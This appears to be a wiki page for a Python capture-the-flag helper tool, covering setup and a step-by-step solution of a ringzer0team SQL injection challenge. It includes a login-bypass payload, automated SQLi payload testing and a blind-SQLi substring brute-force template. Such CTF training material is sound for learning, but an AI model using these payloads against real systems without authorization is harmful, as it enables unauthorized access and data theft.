# Welcome to the CTFTool wiki!
To install on ubuntu, you can run ./setup.sh and then follow the instruction.  
To install on windows, use the same logic but DIY.

To use the tool, you have multiple options:
1. You can launch main.py to launch the web browser and then use the IPython interactive console to interact with the tools and the browser.
2. You can use the template_for_custom_run.py file to create your own script if needed.
3. The **easiest method** is to use Visual Studio Code (cross platform). Once VS Code is installed, install the extension "donjayamanne.python". Then, follow these instructions:
Open the main.py file -> Right click -> "Run Python File in Terminal". If Burp is not running with the proxy using "127.0.0.1:8080", the launch will fail because it uses the defaults arguments (where Burp is assumed to be used). If it happens, in the terminal press the up arrow and give the arguments to match your case. Once everything is running fine, open the file "empty_for_REPL_with_import.py" to create you function using the python REPL. ex: add some logic or a function, select the added code, Right click -> "Run Selection/Line in Python Terminal" -> Press enter. If you created a function, you can then call it in the terminal. Multi-line support is suppose to come soon.
4. The **more powerfull method** is to use Pycharm by running the main.py in the console (select everything from the import down to the last line before the " if __name__ == "__main__": "), right click and Execute selection in console. Do make sure that the console is running with python 3.5+ with psutil installed as explained here: https://stackoverflow.com/questions/22913490/keyboard-interrupt-in-debug-mode-pycharm. Once everything is up and running, you can either write code in the console or in any python file and send it to the console. CTRL+C is also well handled and it stops whatever long loop is running, remove whatever is written but will never kill the running browser.

First of all, call Tools.utils.get_usefull_functions() and have a look around.  
In Tools, you have multiple usefull tools like Tools.SQLiTool or Tools.XSSTool.  

# SQLiTool - SQL Injection:  
This is a step by step example using the first SQLi challenge on https://ringzer0team.com.  
The link to the challenge is: https://ringzer0team.com/challenges/1  

Before everything, make sure everything is installed and it can run without problem.


Step 1: Start the tool.  
By default, the tool is designed to be started with Burp as a proxy on 127.0.0.1:8080 and this github project as URL. In my case, I will start the tool without proxy: 

    python main.py --no-proxy -u https://ringzer0team.com/login


Step 2: Login.  
The login has been based on ringzer0team login page. You might need to give the tool some info on how to login automatically. In this case I use:  

    mainBrowserTool.login(form_control_index=2)  


Step 3: Access the challenge.  

    mainBrowserTool.browser.get("https://ringzer0team.com/challenges/1")  


Step 4: define a function to simplify the exploit.  
To do this, I look in the page to find the name of the element where I input the payload, how to click find and click the button (is there an ID?, do I go by class name?, etc.) and where is the result displayed.  

    def do_challenge_1(text):  
        mainBrowserTool.browser.find_element_by_name("username").send_keys(text)  
        mainBrowserTool.wait_for_page_load_after_element_click(mainBrowserTool.browser.find_elements_by_class_name('form-control')[2])  
        mainBrowserTool.remove_password_type()  
        print(mainBrowserTool.browser.find_element_by_class_name('alert').text)  
        if "GOOD JOB! FLAG" in mainBrowserTool.browser.find_element_by_class_name('alert').text:  
            return True #Used for automatic tests
        else:
            return False


Step 5: Exploit.

    do_challenge_1('admin')  
    do_challenge_1("admin' OR '1'='1")  


More possibilities:  
- Use automatic SQLi tests:  
It is also possible to automate the detection using the list of payloads in the SQLiTool: 
Tools.SQLiTool.try_default_SQLi_tests(do_challenge_1)  
You then need to manually interpret the result/output.  

- When you are in front of a blind SQLi, once you have the function that defines the logic, you can use the built-in brute force function (based on substr logic):  
def general_brute_force_substr(func, payload, letters="", lower=False, upper=False, number=False, punct=False)  
To use it, you need to give it a template of a payload to use, for example: "' and substr((select version()),1,[count])=[letters] --". Here, [count] and [letters] will be replaced by the bruteforce values.  



## More to come...